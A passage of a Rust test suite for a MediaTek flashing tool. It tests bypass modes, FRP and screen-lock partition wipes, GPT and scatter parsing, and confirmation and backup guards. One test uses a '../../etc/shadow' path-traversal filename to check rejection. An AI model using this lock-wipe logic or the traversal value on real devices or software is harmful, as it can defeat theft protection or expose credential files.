            ("sla_bypass", MtkBypassMode::SlaBypass),
        ] {
            assert_eq!(
                parse_bypass_mode(text).unwrap(),
                want,
                "mode {text} must map to its variant"
            );
        }
    }

    #[test]
    fn standard_mode_refuses_protected_brom() {
        // An unprotected BROM can be opened by a plain verified DA session.
        assert!(standard_mode_refuses_protected(false).is_ok());
        // A protected one cannot: the refusal must name the modes that work.
        let msg = standard_mode_refuses_protected(true).unwrap_err();
        assert!(msg.contains("brom_exploit"), "{msg}");
        assert!(msg.contains("da_auth_bypass"), "{msg}");
        assert!(msg.contains("protected"), "{msg}");
    }

    #[test]
    fn skip_auth_is_reported_as_ignored_not_as_an_action() {
        // The flag is CLI-compatible only; it must never read as work done.
        let report = bypass_report(
            serde_json::json!({"bypass": "standard", "status": "ok"}),
            true,
        );
        let parsed: serde_json::Value = serde_json::from_str(&report).unwrap();
        assert_eq!(parsed["skip_auth"], "not a DA command (ignored)");
        // Without the flag the key is absent (nothing to report).
        let report = bypass_report(
            serde_json::json!({"bypass": "standard", "status": "ok"}),
            false,
        );
        let parsed: serde_json::Value = serde_json::from_str(&report).unwrap();
        assert!(parsed.get("skip_auth").is_none());
    }

    #[test]
    fn custom_payload_with_empty_path_fails_before_usb() {
        let config = MtkBypassConfig {
            mode: MtkBypassMode::CustomPayload("  ".to_string()),
            ..Default::default()
        };
        let err = mtk_bypass_unified("1:1", "auto", None, config).unwrap_err();
        assert!(matches!(err, BridgeError::InvalidArgument(_)));
    }

    #[test]
    fn test_scatter_parse_basic() {
        let content = r#"
version: 1.0
platform: MT6765
project: test
block_size: 512

partition_name: boot
linear_start_addr: 0x0
partition_size: 0x4000000
type: NORMAL_ROM
filename: boot.img
is_download: true
region: EMMC_USER
storage: HW_STORAGE_EMMC
"#;
        std::fs::write("/tmp/test_scatter.txt", content).unwrap();
        let scatter = ScatterFile::parse("/tmp/test_scatter.txt").unwrap();
        assert_eq!(scatter.entries.len(), 1);
        assert_eq!(scatter.entries[0].partition_name, "boot");
        assert_eq!(scatter.entries[0].length, 0x4000000);
    }

    #[test]
    fn test_write_scatter_file_roundtrips_through_parser() {
        // Simulated Samsung MTK GPT: bootloader-area partitions plus big data.
        let parts = vec![
            ("preloader".to_string(), 0x0u64, 0x200000u64),
            ("boot".to_string(), 0x200000, 0x4000000),
            ("vbmeta".to_string(), 0x4200000, 0x1000),
            ("super".to_string(), 0x10000000, 5 * 1024 * 1024 * 1024u64),
            (
                "userdata".to_string(),
                0x200000000,
                100 * 1024 * 1024 * 1024u64,
            ),
        ];
        let path = "/tmp/test_scatter_gpt.txt";
        let msg = write_scatter_file(&parts, path).unwrap();
        assert!(msg.contains("5 partitions"));
        assert!(msg.contains("3 downloadable"));

        let scatter = ScatterFile::parse(path).unwrap();
        let mut by_name = std::collections::HashMap::new();
        for e in &scatter.entries {
            by_name.insert(e.partition_name.clone(), e);
        }
        assert_eq!(by_name.len(), 3, "big partitions must be filtered out");
        assert_eq!(by_name["preloader"].length, 0x200000);
        assert_eq!(by_name["preloader"].start_addr, 0x0);
        assert_eq!(by_name["boot"].filename, "boot.img");
        assert_eq!(by_name["boot"].is_download, true);
        assert_eq!(by_name["boot"].operation_type, "UPDATE");
        assert_eq!(by_name["boot"].storage_type, 1);
        let _ = std::fs::remove_file(path);
    }

    #[test]
    fn mtk_frp_entry_points_refuse_missing_confirmation_before_device_lookup() {
        let err = mtk_frp_bypass("not-a-device", "missing-da", "missing-scatter", false)
            .unwrap_err();
        assert!(err.to_string().contains("--i-understand"), "{err}");

        let err = mtk_frp_bypass_gpt("not-a-device", "missing-da", false).unwrap_err();
        assert!(err.to_string().contains("--i-understand"), "{err}");

        let err = mtk_frp_brom_auto("not-a-device", "missing-da-dir", false).unwrap_err();
        assert!(err.to_string().contains("--i-understand"), "{err}");

        let err = mtk_flash_flow(
            "not-a-device",
            "missing-da",
            "missing-scatter",
            "",
            MtKOperations {
                frp_bypass: true,
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(err.to_string().contains("--i-understand"), "{err}");
    }

    #[test]
    fn frp_lock_partitions_cover_common_names() {
        // The lock partition set must cover the standard MTK FRP locations
        // (both modern eMMC GPT names and legacy protect/nvdata names).
        let lock_parts = [
            "frp",
            "frp_a",
            "frp_b",
            "nvdata",
            "persistent",
            "metadata",
            "protect1",
            "protect2",
            "protect_s",
            "keystore",
            "oemkeystore",
        ];
        for want in [
            "frp",
            "nvdata",
            "metadata",
            "persistent",
            "protect1",
            "keystore",
        ] {
            assert!(
                lock_parts.contains(&want),
                "lock partition set missing {want}"
            );
        }
        // A realistic MTK eMMC partition list should trigger several wipes.
        let gpt_names = ["boot", "frp", "nvdata", "metadata", "userdata", "system"];
        let matched: Vec<&str> = lock_parts
            .iter()
            .filter(|n| gpt_names.contains(n))
            .copied()
            .collect();
        assert_eq!(matched, vec!["frp", "nvdata", "metadata"]);
    }

    #[test]
    fn frp_zero_fill_payload_shape() {
        // zero_fill_partition builds a 0xF2 payload with name, start, size, is_download=1.
        let name = "frp";
        let start = 0x1000u64;
        let size = 0x1000u64;
        let mut payload = Vec::new();
        payload.extend_from_slice(&name.len().to_be_bytes());
        payload.extend_from_slice(name.as_bytes());
        payload.extend_from_slice(&start.to_be_bytes());
        payload.extend_from_slice(&size.to_be_bytes());
        payload.extend_from_slice(&1u32.to_be_bytes());
        // name_len(usize=8) + "frp"(3) + start(8) + size(8) + is_download(4) = 31 bytes
        let name_len = name.len().to_be_bytes();
        assert_eq!(payload.len(), 8 + 3 + 8 + 8 + 4);
        assert_eq!(&payload[0..8], &name_len);
        assert_eq!(&payload[8..11], b"frp");
        assert_eq!(&payload[11..19], &0x1000u64.to_be_bytes());
        assert_eq!(&payload[19..27], &0x1000u64.to_be_bytes());
        assert_eq!(&payload[27..31], &1u32.to_be_bytes());
    }

    #[test]
    fn test_gpt_parse_via_shared_parser() {
        // Build a minimal valid GPT: LBA0 protective MBR, LBA1 header, LBA2 entries.
        let mut gpt = vec![0u8; 512 * 8];
        gpt[0x1FE] = 0x55;
        gpt[0x1FF] = 0xAA;
        let h = &mut gpt[512..1024];
        h[0..8].copy_from_slice(b"EFI PART");
        h[8..12].copy_from_slice(&4u32.to_le_bytes()); // revision 1.0
        h[12..16].copy_from_slice(&92u32.to_le_bytes()); // header size
        h[72..80].copy_from_slice(&2u64.to_le_bytes()); // partition_entry_lba
        h[80..84].copy_from_slice(&2u32.to_le_bytes()); // num_partition_entries
        h[84..88].copy_from_slice(&128u32.to_le_bytes()); // entry size
                                                          // Entry 0: boot, LBA 0x1000..0x1100
        let e = &mut gpt[1024..1152];
        e[32..40].copy_from_slice(&0x1000u64.to_le_bytes());
        e[40..48].copy_from_slice(&0x10ffu64.to_le_bytes());
        let name = b"boot";
        for (i, c) in name.iter().enumerate() {
            e[56 + i * 2] = *c;
        }
        // Entry 1: userdata, LBA 0x2000..0x4000
        let e = &mut gpt[1152..1280];
        e[32..40].copy_from_slice(&0x2000u64.to_le_bytes());
        e[40..48].copy_from_slice(&0x3fffu64.to_le_bytes());
        let name = b"userdata";
        for (i, c) in name.iter().enumerate() {
            e[56 + i * 2] = *c;
        }

        let parsed = crate::qualcomm::gpt::QcomGpt::parse(&gpt).unwrap();
        assert_eq!(parsed.entries.len(), 2);
        assert_eq!(parsed.entries[0].name, "boot");
        assert_eq!(parsed.entries[0].starting_lba, 0x1000);
        assert_eq!(parsed.entries[0].size_bytes, 0x100 * 512);
        assert_eq!(parsed.entries[1].name, "userdata");
        // list_gpt formatting shape: name, start addr, size bytes
        let mapped: Vec<(String, u64, u64)> = parsed
            .entries
            .iter()
            .map(|e| (e.name.clone(), e.starting_lba * 512, e.size_bytes()))
            .collect();
        assert_eq!(mapped[0].0, "boot");
        assert_eq!(mapped[0].1, 0x1000 * 512);
        assert_eq!(mapped[1].2, 0x2000 * 512);
    }

    #[test]
    fn scatter_with_bad_hex_size_is_rejected() {
        // A typo like "0x4ZZZ0000" must be an error, never silently flashed
        // with a zero/partial size at the wrong geometry.
        let content = r#"
version: 1.0
platform: MT6765
partition_name: boot
linear_start_addr: 0x0
partition_size: 0x4ZZZ0000
filename: boot.img
is_download: true
"#;
        std::fs::write("/tmp/test_scatter_bad.txt", content).unwrap();
        let err = ScatterFile::parse("/tmp/test_scatter_bad.txt").unwrap_err();
        assert!(err.contains("invalid hex"), "got: {err}");
    }

    #[test]
    fn scatter_with_path_traversal_filename_is_rejected() {
        let content = r#"
version: 1.0
platform: MT6765
partition_name: boot
linear_start_addr: 0x0
partition_size: 0x4000000
filename: ../../etc/shadow
is_download: true
"#;
        std::fs::write("/tmp/test_scatter_trav.txt", content).unwrap();
        let err = ScatterFile::parse("/tmp/test_scatter_trav.txt").unwrap_err();
        assert!(err.contains("unsafe filename"), "got: {err}");
    }

    #[test]
    fn scatter_with_zero_size_entry_is_rejected() {
        let content = r#"
version: 1.0
platform: MT6765
partition_name: boot
linear_start_addr: 0x0
partition_size: 0x0
filename: boot.img
is_download: true
"#;
        std::fs::write("/tmp/test_scatter_zero.txt", content).unwrap();
        let err = ScatterFile::parse("/tmp/test_scatter_zero.txt").unwrap_err();
        assert!(err.contains("zero partition_size"), "got: {err}");
    }

    #[test]
    fn packet_size_clamp_keeps_default_sane() {
        assert_eq!(DEFAULT_PACKET_SIZE, 64 * 1024);
        assert_eq!(clamp_packet_size(0), DEFAULT_PACKET_SIZE);
        assert_eq!(clamp_packet_size(100), DEFAULT_PACKET_SIZE);
        assert_eq!(clamp_packet_size(512), 512);
        assert_eq!(clamp_packet_size(64 * 1024), 64 * 1024);
        assert_eq!(clamp_packet_size(1024 * 1024), 1024 * 1024);
        assert_eq!(clamp_packet_size(1024 * 1024 + 1), DEFAULT_PACKET_SIZE);
        assert_eq!(clamp_packet_size(usize::MAX), DEFAULT_PACKET_SIZE);
    }

    #[test]
    fn parse_part_op_requires_part_and_file() {
        assert_eq!(
            parse_part_op("boot=boot.img", "--read").unwrap(),
            ("boot".to_string(), "boot.img".to_string())
        );
        let err = parse_part_op("boot", "--read").unwrap_err();
        assert!(
            err.contains("--read") && err.contains("part=file"),
            "error must name the flag and part=file: {err}"
        );
        let err = parse_part_op("=boot.img", "--write").unwrap_err();
        assert!(
            err.contains("--write") && err.contains("part=file") && err.contains("empty partition"),
            "{err}"
        );
        let err = parse_part_op("boot=", "--write").unwrap_err();
        assert!(
            err.contains("--write") && err.contains("part=file") && err.contains("empty file"),
            "{err}"
        );
    }

    #[test]
    fn resolve_gpt_partition_is_exact_only() {
        let parts = vec![
            ("boot".to_string(), 0x1000u64, 0x1000u64),
            ("boot_a".to_string(), 0x2000, 0x1000),
            ("system_a".to_string(), 0x3000, 0x1000),
        ];
        let hit = resolve_gpt_partition(&parts, "boot_a").unwrap();
        assert_eq!(hit.1, 0x2000);
        assert!(resolve_gpt_partition(&parts, "bootx").is_none());
        // No fuzzy/A-B fallback: "system" must not resolve to "system_a".
        assert!(resolve_gpt_partition(&parts, "system").is_none());
    }

    #[test]
    fn validate_emergency_options_blocks_destructive_combinations() {
        let read_write = EmergencyOptions {
            read: Some(("boot".into(), "boot.img".into())),
            write: Some(("boot".into(), "boot.img".into())),
            ..Default::default()
        };
        let err = validate_emergency_options(&read_write).unwrap_err();
        assert!(err.contains("choose only one of --read/--write/--erase"), "{err}");

        let list_erase = EmergencyOptions {
            list: true,
            erase: Some("userdata".into()),
            i_understand: true,
            ..Default::default()
        };
        let err = validate_emergency_options(&list_erase).unwrap_err();
        assert!(err.contains("--list"), "{err}");

        // Unconfirmed write/erase must be rejected here, i.e. before any USB.
        let unconfirmed_write = EmergencyOptions {
            write: Some(("boot".into(), "boot.img".into())),
            ..Default::default()
        };
        let err = validate_emergency_options(&unconfirmed_write).unwrap_err();
        assert!(err.contains("--i-understand"), "{err}");

        let unconfirmed_erase = EmergencyOptions {
            erase: Some("userdata".into()),
            ..Default::default()
        };
        let err = validate_emergency_options(&unconfirmed_erase).unwrap_err();
        assert!(err.contains("--i-understand"), "{err}");

        let confirmed_write = EmergencyOptions {
            write: Some(("boot".into(), "boot.img".into())),
            i_understand: true,
            ..Default::default()
        };
        assert!(validate_emergency_options(&confirmed_write).is_ok());

        // The default (no operand) is the read-only capabilities report.
        assert!(validate_emergency_options(&EmergencyOptions::default()).is_ok());
        assert!(validate_emergency_options(&EmergencyOptions {
            list: true,
            ..Default::default()
        })
        .is_ok());
    }

    #[test]
    fn emergency_options_default_is_read_only() {
        let opts = EmergencyOptions::default();
        assert!(opts.read.is_none() && opts.write.is_none() && opts.erase.is_none());
        assert!(!opts.list);
        assert!(!opts.dry_run);
        assert!(!opts.no_verify);
        assert!(!opts.reboot);
        assert!(!opts.no_backup);
        assert!(!opts.i_understand);
        assert!(opts.backup_dir.is_none());
    }

    #[test]
    fn emergency_backup_cap_boundary() {
        // The in-memory undo image is bounded at 512 MiB: at/below the cap a
        // backup is mandatory, one byte above it the write needs an explicit
        // --no-backup --i-understand.
        assert_eq!(EMERGENCY_BACKUP_CAP, 512 * 1024 * 1024);
        assert!(emergency_backup_fits(0));
        assert!(emergency_backup_fits(EMERGENCY_BACKUP_CAP));
        assert!(!emergency_backup_fits(EMERGENCY_BACKUP_CAP + 1));
    }

    #[test]
    fn emergency_read_only_flag_tracks_flash_mutation() {
        // `read_only` must describe the run: listing and --read never write
        // flash, --dry-run never writes, and only a real write/erase does.
        assert!(emergency_is_read_only(&EmergencyOptions::default()));
        assert!(emergency_is_read_only(&EmergencyOptions {
            list: true,
            ..Default::default()
        }));
        assert!(emergency_is_read_only(&EmergencyOptions {
            read: Some(("boot".into(), "boot.img".into())),
            ..Default::default()
        }));
        assert!(emergency_is_read_only(&EmergencyOptions {
            write: Some(("boot".into(), "boot.img".into())),
            i_understand: true,
            dry_run: true,
            ..Default::default()
        }));
        assert!(emergency_is_read_only(&EmergencyOptions {
            erase: Some("userdata".into()),
            i_understand: true,
            dry_run: true,
            ..Default::default()
        }));
        assert!(!emergency_is_read_only(&EmergencyOptions {
            write: Some(("boot".into(), "boot.img".into())),
            i_understand: true,
            ..Default::default()
        }));
        assert!(!emergency_is_read_only(&EmergencyOptions {
            erase: Some("userdata".into()),
            i_understand: true,
            ..Default::default()
        }));
    }

    #[test]
    fn emergency_mode_refuses_unconfirmed_write_before_touching_usb() {
        // The confirmation check runs before open_da_session, so even a
        // non-existent DA/target must yield the confirmation error, proving no
        // device I/O was attempted.
        let opts = EmergencyOptions {
            write: Some(("boot".into(), "boot.img".into())),
            ..Default::default()
        };
        let err = mtk_emergency_mode_opts("1:1", "/missing/da.bin", &opts).unwrap_err();
        assert!(matches!(err, BridgeError::InvalidArgument(_)), "{err}");
        assert!(err.to_string().contains("--i-understand"), "{err}");
    }

    #[test]
    fn emergency_mode_is_not_fabricated_success() {
        // Default call with no device: it must fail instead of printing a
        // made-up "access granted" success.
        let err = mtk_emergency_mode("1:1", "/missing/da.bin").unwrap_err();
        let msg = err.to_string();
        assert!(!msg.contains("granted"), "{msg}");
        assert!(!msg.contains("\"results\""), "{msg}");
    }

    #[test]
    fn emergency_bypass_mode_does_not_fabricate_results() {
        let cfg = MtkBypassConfig {
            mode: MtkBypassMode::EmergencyMode,
            ..Default::default()
        };
        let err = mtk_bypass_unified("1:1", "/missing/da.bin", None, cfg).unwrap_err();
        let msg = err.to_string();
        assert!(
            !msg.contains("Emergency mode"),
            "bypass must not return a stub result string: {msg}"
        );
    }

    #[test]
    fn da_auth_bypass_rejects_single_bin_da() {
        // A single-stage .bin has no DA2 to patch: the mode must refuse it
        // before touching the device rather than silently doing nothing.
        let da = tempfile::Builder::new()
            .suffix(".bin")
            .tempfile()
            .expect("temp da");
        std::fs::write(da.path(), b"MMM\x01not-a-real-da").unwrap();
        let cfg = MtkBypassConfig {
            mode: MtkBypassMode::DaAuthBypass,
            ..Default::default()
        };
        let err = mtk_bypass_unified("1:1", da.path().to_str().unwrap(), None, cfg).unwrap_err();
        assert!(matches!(err, BridgeError::NotSupported(_)), "{err}");
        assert!(err.to_string().contains("V5/V6"), "{err}");
    }

    #[test]
    fn auto_target_requires_exactly_one_mtk_device() {
        assert_eq!(pick_single_target("3:4", &[(1, 2)]).unwrap(), "3:4");
        assert_eq!(pick_single_target("auto", &[(1, 2)]).unwrap(), "1:2");
        assert!(pick_single_target("auto", &[]).is_err());
        let err = pick_single_target("auto", &[(1, 2), (3, 4)]).unwrap_err();
        assert!(matches!(
            err,
            BridgeError::DeviceState(crate::error::DeviceStateError::AmbiguousTarget { count: 2 })
        ));
    }

    #[test]
    fn unknown_bypass_mode_is_not_silently_standard() {
        let err = mtk_bypass_cli("1:1", "/missing/da.bin", "nonsense", None, false).unwrap_err();
        assert!(matches!(err, BridgeError::InvalidArgument(_)), "{err}");
        assert!(err.to_string().contains("nonsense"), "{err}");
    }

    // ------------------------------------------------------------------
    // Pure helpers added with the real-operation commands (no USB).
    // ------------------------------------------------------------------

    fn scatter_entry(name: &str, region: u32) -> ScatterEntry {
        ScatterEntry {
            partition_name: name.to_string(),
            start_addr: 0,
            length: 0x1000,
            filename: format!("{name}.img"),
            is_download: true,
            partition_type: "NORMAL_ROM".to_string(),
            region,
            storage_type: 1,
            reserved: false,
            operation_type: "UPDATE".to_string(),
            backup_type: "NONE".to_string(),
            attributes: HashMap::new(),
        }
    }

    #[test]
    fn discovers_single_scatter_and_rejects_ambiguity() {
        let dir = tempfile::tempdir().unwrap();
        fs::write(
            dir.path().join("MT6765_Android_scatter.txt"),
            "partition_index: SYS0\npartition_name: boot\n",
        )
        .unwrap();
        fs::write(dir.path().join("notes.txt"), "no scatter keys here").unwrap();
        let found = discover_scatter(dir.path()).unwrap();
        assert_eq!(
            found.file_name().and_then(|n| n.to_str()),
            Some("MT6765_Android_scatter.txt")
        );

        // Case-insensitive keys, but a second match must be an error that
        // lists both candidates instead of guessing.
        fs::write(
            dir.path().join("other.txt"),
            "PARTITION_INDEX: SYS1\nPartition_Name: system\n",
        )
        .unwrap();
        let err = discover_scatter(dir.path()).unwrap_err();
        assert!(matches!(err, BridgeError::InvalidArgument(_)), "{err:?}");
        let msg = err.to_string();
        assert!(msg.contains("multiple scatter files"), "{msg}");
        assert!(msg.contains("other.txt"), "{msg}");

        let empty = tempfile::tempdir().unwrap();
        let err = discover_scatter(empty.path()).unwrap_err();
        assert!(err.to_string().contains("no scatter file"), "{err}");
    }

    #[test]
    fn boot_region_entries_are_skipped() {
        assert!(!scatter_region_is_boot(0));
        assert!(scatter_region_is_boot(1));
        assert!(scatter_region_is_boot(2), "EMMC_BOOT_2 is a boot area too");

        let user = scatter_entry("boot", 0);
        assert!(flash_skip_reason(&user).is_none());

        for name in ["boot", "recovery"] {
            let entry = scatter_entry(name, 1);
            let reason = flash_skip_reason(&entry).expect("boot-area entry must be skipped");
            assert!(reason.contains("EMMC_BOOT"), "{reason}");
            assert!(
                reason.contains("--include-boot-regions"),
                "the skip reason must point at the opt-in flag: {reason}"
            );
        }
    }

    #[test]
    fn boot_region_names_map_to_da_boot_partitions() {
        assert_eq!(boot_region_partition_name(0), None);
        assert_eq!(boot_region_partition_name(1), Some("boot1"));
        assert_eq!(boot_region_partition_name(2), Some("boot2"));
        assert_eq!(boot_region_partition_name(9), None);
    }

    #[test]
    fn format_all_targets_are_resolved_present_and_data_aware() {
        let entries = vec![
            scatter_entry("boot", 0),
            scatter_entry("system", 0),
            scatter_entry("preloader", 1), // boot area: never a format target
            scatter_entry("vendor", 0),    // not in the GPT below
        ];
        let gpt = vec![
            "boot_a".to_string(),
            "system".to_string(),
            "userdata".to_string(),
            "cache".to_string(),
            "misc".to_string(),
        ];
        let targets = format_all_targets(&entries, &gpt, false);
        assert_eq!(targets, vec!["boot_a", "system"]);
        assert!(
            !targets.iter().any(|t| t == "preloader" || t == "boot1"),
            "boot-area entries are never formatted"
        );

        let with_data = format_all_targets(&entries, &gpt, true);
        assert_eq!(with_data, vec!["boot_a", "system", "userdata", "cache"]);
    }

    #[test]
    fn ab_slot_fallback_resolution() {
        let names = vec![
            "boot".to_string(),
            "boot_b".to_string(),
            "system_a".to_string(),
            "vendor_b".to_string(),
        ];
        assert_eq!(
            resolve_partition_name("boot", &names).as_deref(),
            Some("boot"),
            "exact match wins"
        );
        assert_eq!(
            resolve_partition_name("system", &names).as_deref(),
            Some("system_a")
        );
        assert_eq!(
            resolve_partition_name("vendor", &names).as_deref(),
            Some("vendor_b")
        );
        assert_eq!(resolve_partition_name("missing", &names), None);
        // _b only
        let only_b = vec!["dtbo_b".to_string()];
        assert_eq!(
            resolve_partition_name("dtbo", &only_b).as_deref(),
            Some("dtbo_b")
        );
        // Never invent a slot that is not present.
        assert_eq!(resolve_partition_name("super", &only_b), None);
        // Image candidates also accept the .lz4 variant.
        let cands = image_filename_candidates("boot.img");
        assert!(cands.contains(&"boot.img".to_string()));
        assert!(cands.contains(&"boot.img.lz4".to_string()));
    }

    /// Minimal valid sparse image: one RAW block of 'H' + one DONT_CARE block.
    fn sparse_image_fixture() -> Vec<u8> {
        let mut d = Vec::new();
        d.extend_from_slice(&crate::sparse::SPARSE_MAGIC.to_le_bytes());
        d.extend_from_slice(&1u16.to_le_bytes()); // major
        d.extend_from_slice(&0u16.to_le_bytes()); // minor
        d.extend_from_slice(&28u16.to_le_bytes()); // file header size
        d.extend_from_slice(&12u16.to_le_bytes()); // chunk header size
        d.extend_from_slice(&512u32.to_le_bytes()); // block size
        d.extend_from_slice(&2u32.to_le_bytes()); // total output blocks
        d.extend_from_slice(&2u32.to_le_bytes()); // chunk count
        d.extend_from_slice(&0u32.to_le_bytes()); // checksum
                                                  // RAW: 1 block
        d.extend_from_slice(&0xCAC1u16.to_le_bytes());
        d.extend_from_slice(&0u16.to_le_bytes());
        d.extend_from_slice(&1u32.to_le_bytes());
        d.extend_from_slice(&(12u32 + 512).to_le_bytes());
        d.extend_from_slice(&vec![b'H'; 512]);
        // DONT_CARE: 1 block
        d.extend_from_slice(&0xCAC3u16.to_le_bytes());
        d.extend_from_slice(&0u16.to_le_bytes());
        d.extend_from_slice(&1u32.to_le_bytes());
        d.extend_from_slice(&12u32.to_le_bytes());
        d
    }

    #[test]
    fn normalization_expands_sparse_and_lz4() {
        use std::io::Write as _;

        let sparse = sparse_image_fixture();
        let expected_len = 2 * 512;

        // Sparse only.
        let raw = normalize_image(sparse.clone()).unwrap();
        assert_eq!(raw.len(), expected_len);
        assert!(raw[..512].iter().all(|&b| b == b'H'));
        assert!(raw[512..].iter().all(|&b| b == 0));

        // LZ4-wrapped sparse (vendors ship boot.img.lz4 containing sparse).
        let mut enc = lz4_flex::frame::FrameEncoder::new(Vec::new());
        enc.write_all(&sparse).unwrap();
        let compressed = enc.finish().unwrap();
        assert!(compressed.starts_with(&LZ4_FRAME_MAGIC));
        let raw_from_lz4 = normalize_image(compressed).unwrap();
        assert_eq!(raw_from_lz4, raw, "compressed bytes must never be flashed");

        // Plain raw image passes through untouched.
        let plain = vec![0x5Au8; 700];
        assert_eq!(normalize_image(plain.clone()).unwrap(), plain);
    }

    /// Build a raw disk image (from LBA0) with a protective MBR, a GPT header
    /// at `sector`, and two entries at LBA2.
    fn gpt_disk_fixture(sector: usize) -> Vec<u8> {
        let mut d = vec![0u8; sector * 8];
        d[510] = 0x55;
        d[511] = 0xAA;
        let rec = 446;
        d[rec + 4] = 0xEE;
        d[rec + 8..rec + 12].copy_from_slice(&1u32.to_le_bytes()); // start LBA
        d[rec + 12..rec + 16].copy_from_slice(&1u32.to_le_bytes()); // size in LBA

        let h = sector;
        d[h..h + 8].copy_from_slice(b"EFI PART");
        d[h + 8..h + 12].copy_from_slice(&0x0001_0000u32.to_le_bytes());
        d[h + 12..h + 16].copy_from_slice(&92u32.to_le_bytes());
        d[h + 24..h + 32].copy_from_slice(&1u64.to_le_bytes()); // current LBA
        d[h + 32..h + 40].copy_from_slice(&7u64.to_le_bytes()); // backup LBA
        d[h + 72..h + 80].copy_from_slice(&2u64.to_le_bytes()); // entries LBA
        d[h + 80..h + 84].copy_from_slice(&2u32.to_le_bytes());
        d[h + 84..h + 88].copy_from_slice(&128u32.to_le_bytes());

        let mut entry = |idx: usize, name: &str, first: u64, last: u64| {
            let e = 2 * sector + idx * 128;
            d[e..e + 16].copy_from_slice(&[0x11; 16]); // partition type GUID
            d[e + 16..e + 32].copy_from_slice(&[0x22; 16]); // unique GUID
            d[e + 32..e + 40].copy_from_slice(&first.to_le_bytes());
            d[e + 40..e + 48].copy_from_slice(&last.to_le_bytes());
            for (i, c) in name.encode_utf16().enumerate() {
                d[e + 56 + i * 2..e + 58 + i * 2].copy_from_slice(&c.to_le_bytes());
            }
        };
        entry(0, "boot", 3, 4); // 2 sectors
        entry(1, "userdata", 5, 6); // 2 sectors
        d
    }

    #[test]
    fn gpt_header_parses_at_512_and_4096_sector_sizes() {
        for sector in GPT_SECTOR_SIZES {
            let disk = gpt_disk_fixture(sector);
            assert_eq!(
                detect_gpt_header(&disk),
                Some((sector, sector)),
                "header must be detected at {sector}-byte sectors"
            );
            let parts = parse_gpt_disk_image(&disk).unwrap();
            assert_eq!(parts.len(), 2);
            assert_eq!(parts[0].0, "boot");
            assert_eq!(parts[0].1, 3 * sector as u64, "LBA scaled by sector size");
            assert_eq!(parts[0].2, 2 * sector as u64);
            assert_eq!(parts[1].0, "userdata");
            assert_eq!(parts[1].1, 5 * sector as u64);
            assert_eq!(parts[1].2, 2 * sector as u64);
        }
        // No GPT at all: clean error, never fabricated partitions.
        assert!(detect_gpt_header(&[0u8; 8192]).is_none());
        assert!(parse_gpt_disk_image(&[0u8; 8192]).is_err());
    }

    #[test]
    fn gpt_fallback_locates_header_via_protective_mbr() {
        // Header NOT at LBA1; the protective MBR entry points at LBA4, where
        // the header lives. Must still be found (MBR locates, never fabricates).
        let sector = 512usize;
        let disk = gpt_disk_fixture(sector);
        let mut moved = vec![0u8; sector * 8];
        moved[510] = 0x55;
        moved[511] = 0xAA;
        moved[446 + 4] = 0xEE;
        moved[446 + 8..446 + 12].copy_from_slice(&4u32.to_le_bytes());
        // header at LBA4
        let h = 4 * sector;
        moved[h..h + 92].copy_from_slice(&disk[sector..sector + 92]);
        // entries at LBA6 (rewrite entry_lba in the copied header)
        moved[h + 72..h + 80].copy_from_slice(&6u64.to_le_bytes());
        let e = 6 * sector;
        moved[e..e + 128].copy_from_slice(&disk[2 * sector..2 * sector + 128]);
        assert_eq!(detect_gpt_header(&moved), Some((h, sector)));
        let parts = parse_gpt_disk_image(&moved).unwrap();
        assert_eq!(parts.len(), 1);
        assert_eq!(parts[0].0, "boot");
    }

    #[test]
    fn screen_lock_partition_lists() {
        let base = screen_lock_partitions(false);
        for want in [
            "metadata",
            "persistent",
            "keystore",
            "oemkeystore",
            "protect1",
            "protect2",
            "misc",
        ] {
            assert!(base.contains(&want), "missing {want}: {base:?}");
        }
        for absent in ["userdata", "cache", "nvdata", "frp"] {
            assert!(
                !base.contains(&absent),
                "{absent} must not be in the default screen-lock wipe"
            );
        }

        let wipe = screen_lock_partitions(true);
        for want in ["userdata", "cache", "nvdata"] {
            assert!(wipe.contains(&want), "missing {want} with --wipe-userdata");
        }
        // FRP belongs to mtk-frp-*, never to the screen-lock command.
        assert!(!wipe.contains(&"frp"));
    }

    /// Oppo/Realme keep factory/identity state in `opporeserve*` /
    /// `oplusreserve*`. Neither the FRP wipe nor the screen-lock wipe nor a
    /// bulk format may ever target them — wiping those on a working device is
    /// unrecoverable. Layouts distilled from the analysed scatters
    /// (device_coverage.md §4.3): `opporeserve1/2/3` + `oppo_custom` on the
    /// Oppo set, `oplusreserve1/2/3` + `oplus_custom` on the oplus set.
    #[test]
    fn vendor_reserve_partitions_are_never_erase_targets() {
        for reserve in [
            "opporeserve1",
            "opporeserve2",
            "opporeserve3",
            "oplusreserve1",
            "oplusreserve2",
            "oplusreserve3",
            "oppo_custom",
            "oplus_custom",
            // A/B suffixes must not sneak past the prefix check either.
            "opporeserve1_a",
            "oplusreserve2_b",
        ] {
            assert!(
                is_vendor_reserve_partition(reserve),
                "{reserve} must be recognised as vendor reserve"
            );
        }
        for normal in ["frp", "frp_a", "metadata", "persistent", "userdata", "super"] {
            assert!(
                !is_vendor_reserve_partition(normal),
                "{normal} is not a vendor reserve"
            );
        }

        let frp_parts = frp_lock_partitions();
        let lock_parts = screen_lock_partitions(true);
        for reserve in ["opporeserve1", "oplusreserve1", "oppo_custom", "oplus_custom"] {
            assert!(
                !frp_parts.contains(&reserve),
                "{reserve} must not be in the FRP wipe list"
            );
            assert!(
                !lock_parts.contains(&reserve),
                "{reserve} must not be in the screen-lock wipe list"
            );
        }
    }

    /// A format-all on an Oppo/Realme layout resolves `frp` and the Android 10+
    /// `super` case but must exclude the vendor-reserve partitions even when
    /// the scatter lists them and they resolve in the device GPT.
    #[test]
    fn format_all_targets_skip_oppo_and_oplus_vendor_reserves() {
        // Oppo A/B + super layout (oppo scatter family: due/empat/engkah/
        // lime/pipit/seke/tri).
        let oppo_entries = vec![
            scatter_entry("frp", 0),
            scatter_entry("super", 0),
            scatter_entry("opporeserve1", 0),
            scatter_entry("opporeserve2", 0),
            scatter_entry("opporeserve3", 0),
            scatter_entry("oppo_custom", 0),
        ];
        let oppo_gpt = vec![
            "frp".to_string(),
            "super".to_string(),
            "opporeserve1".to_string(),
            "opporeserve2".to_string(),
            "opporeserve3".to_string(),
            "oppo_custom".to_string(),
        ];
        let targets = format_all_targets(&oppo_entries, &oppo_gpt, false);
        assert!(targets.contains(&"frp".to_string()), "{targets:?}");
        assert!(targets.contains(&"super".to_string()), "{targets:?}");
        for reserve in ["opporeserve1", "opporeserve2", "opporeserve3", "oppo_custom"] {
            assert!(
                !targets.iter().any(|t| t == reserve),
